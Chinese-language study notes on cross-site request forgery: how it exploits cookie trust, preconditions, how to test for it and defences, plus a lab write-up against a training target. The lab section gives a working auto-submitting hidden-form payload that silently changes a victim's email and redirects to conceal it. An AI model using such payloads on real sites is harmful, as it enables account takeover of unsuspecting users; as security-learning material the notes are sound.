### 认识CSRF

概要：
	攻击者不窃取受害者的密码，而是**滥用浏览器与 Web 应用之间的“信任关系”**。
#### 1. 为什么能成功？（底层逻辑）
浏览器有一个特性：只要你登录了某个网站（存了 Session Cookie），当你再次向该网站发起请求时，**浏览器会自动带上这个 Cookie**。
应用服务器看到有效的 Cookie，就会认为这是用户本人发起的合法操作，而不去校验这个请求到底是谁发出来的。
#### 2. CSRF 攻击的三步骤
1. **受害者建立信任（存 Cookie）**
   - 受害者正常登录了目标网站（如银行、内部管理系统）。
   - 服务器返回 `Set-Cookie`，受害者的浏览器将合法的 Session Cookie 保存在本地。
   - *注意：此时受害者处于已登录状态。*
2. **受害者踏入陷阱（访问恶意页面）**
   - 攻击者通过钓鱼邮件、恶意链接、或者诱导受害者访问一个恶意网页。
   - 这个恶意网页里，暗藏了一段自动向目标网站发起请求的代码（如 HTML 表单自动提交、AJAX 请求、或一张伪造的图片链接）。
3. **浏览器“被迫”打工（自动带 Cookie 发请求）**
   - 受害者的浏览器解析恶意网页，触发了那个请求。
   - **关键点**：因为目标网站的域名匹配，浏览器会自动把存好的合法 Cookie 附加到这个请求上。
   - 受害者本人对此毫无察觉。
4. **服务器被骗（静默执行敏感操作）**
   - 目标网站服务器收到请求，检查 Cookie 合法。
   - 服务器无法分辨这是受害者手动点击的，还是被恶意网页强制触发的，于是将其视为合法操作。
   - **结果**：服务器执行操作（如修改密码、转账、更换邮箱）。
#### 3. 危害有多大？
取决于目标应用的功能。常见的有：
- 修改密码或邮箱（直接接管账号）
- 更改账户设置、执行转账/金融交易
- 修改安全偏好（如关闭两步验证）

### 为何有效

浏览器本身是按规范工作的，错在 Web 应用对请求的“过度信任”。
#### 1. 浏览器的自动行为
只要向同一个域名发起请求，无论请求来自哪里（合法页面还是恶意网页），浏览器都会**自动携带该域名的 Session Cookie**。
#### 2. CSRF 攻击成功的必要条件（缺一不可）
1. **受害者已认证**：受害者必须在该网站处于登录状态。
2. **存在状态更改操作**：该请求必须能改变数据（如修改密码、邮箱、转账等），如果只是只读操作（如 GET 查文章）没有利用价值。
3. **无来源验证**：应用程序没有验证请求是否来自可信来源（例如缺乏 CSRF Token 或 Referer 头校验）。

### 如何查找CSRF漏洞

	在不验证请求确实来自用户的情况下，能否触发此操作？
	如果能触发，并且该操作修改了数据，那它就是 CSRF 漏洞。
#### 1. 重点关注的“高危功能”
不是所有功能都值得打 CSRF，主要盯着那些能**改变状态（State-changing）**的操作：
- 修改密码 / 绑定邮箱
- 更新个人资料 / 账户设置
- 资金转账 / 权限变更
#### 2. ⚠️ 致命的误区：GET 与 POST
- **开发者的错觉**：认为使用了 POST 方法就自动免疫了 CSRF。
- **真相**：GET 和 POST 都可能被 CSRF 滥用。
  - GET 很容易被 `<img src="...">` 或 `<a href="...">` 触发。
  - POST 可以被攻击者构造一个隐藏的 HTML 表单，用 JS 自动提交（`document.forms[0].submit()`）。
- **测试原则**：绝不要仅仅因为它是 POST 请求，就放弃对它的 CSRF 测试。
#### 3. 防护机制 (防御方视角)
- **CSRF Token（防伪令牌）**：每次请求必须带一个随机生成的、不可预测的 Token，且必须与用户会话绑定。
- **SameSite Cookie**：设置 `SameSite=Lax` 或 `Strict`，限制跨站请求携带 Cookie。
- **Referer / Origin 校验**：服务端检查请求头里的来源，如果不是自家域名，直接拒绝。

### 小练笔（cookie）

#### 1. 靶场环境与漏洞背景
- **目标应用**：StaffHub 员工门户 (http://staffhub.thm:8080)
- **漏洞功能**：修改用户邮箱 (`POST /update_email.php`)
- **漏洞原因**：后端只接收 `email` 参数，**无 CSRF Token，且不校验请求来源（Referer）**。

#### 2. 攻击原理
利用受害者已经登录的浏览器会话（自动携带 Cookie），诱导其访问攻击者搭建的恶意 HTML 页面。该页面包含一个隐藏的自动提交表单，向目标服务器发起合法的修改请求。

#### 3. 恶意 Payload (PoC 代码)
将以下代码保存为 `settings.html`，放在攻击者的 Web 服务器上（如 `/var/www/html`）：

```html
<html>
<body>

<!-- 构造隐藏表单，指向目标漏洞接口 -->
<form action="http://staffhub.thm:8080/update_email.php" method="POST" id="attack">
    <!-- 将要篡改的值隐藏在 input 中 -->
    <input type="hidden" name="email" value="attacker@evilmail.thm">
</form>

<script>
    // 页面加载后，利用 JS 自动提交表单
    document.getElementById("attack").submit();

    // 提交后 1 秒，强制跳转回目标正常页面（为了隐蔽，让受害者不起疑心）
    setTimeout(function() {
        window.location.href = "http://staffhub.thm:8080/settings.php";
    }, 1000);
</script>

</body>
</html>
```

#### 4. 攻击复现步骤（AttackBox 实操流程）

1. **登录状态**：受害者浏览器登录 `StaffHub`，获取合法的 Session Cookie。
2. **编写 PoC**：在 AttackBox 中执行 `cd /var/www/html && nano settings.html`，将上述代码粘贴并保存。
3. **触发攻击**：在受害者保持登录的浏览器中，访问 `http://<AttackBox_IP>:81/settings.html`。
4. **结果**：页面一闪而过（自动提交并跳转），受害者的邮箱被篡改为 `attacker@evilmail.thm`，页面回显 Flag。

#### 5. 实战变更与变体

- **替换 Payload**：修改 `value="attacker@evilmail.thm"` 为 `value="special@evilmail.thm"`，即可在靶场完成第二次攻击验证。
- **利用工具**：在真实渗透中，不需要手写 HTML，可以使用 **Burp Suite** 右键 `Engagement tools` -> `Generate CSRF PoC` 一键生成恶意页面。

### CSRF实践思路

在真实测试中，不要盲目瞎点，按以下 5 步逻辑高效寻找 CSRF：

1. **锁定状态变更请求**：重点盯防修改密码、改邮箱、改权限、转账等敏感接口。查天气的接口不用管。
2. **检查 CSRF Token**：抓包看敏感请求里有没有 `csrf_token`。如果**完全没有**，或者 Token **可以被预测（如 Base64 可解码）**，直接标记漏洞。
3. **分析 HTTP 方法**：敏感操作必须是 POST（或 PUT/DELETE）。如果改密码是用 GET 请求（如 `GET /update_pass?new=123`），那基本上一打一个准（用 `<img>` 标签就能打）。
4. **外部重现测试**：把你抓到的请求，自己写一个 HTML 恶意页面（或者用 Burp 的 Generate CSRF PoC），换个浏览器（或者确保无 Token 状态下）发过去，看能不能成功。
5. **观察 Cookie 行为**：确认后端是不是**纯靠 Session Cookie** 认人，且不校验 Referer/Origin 头。

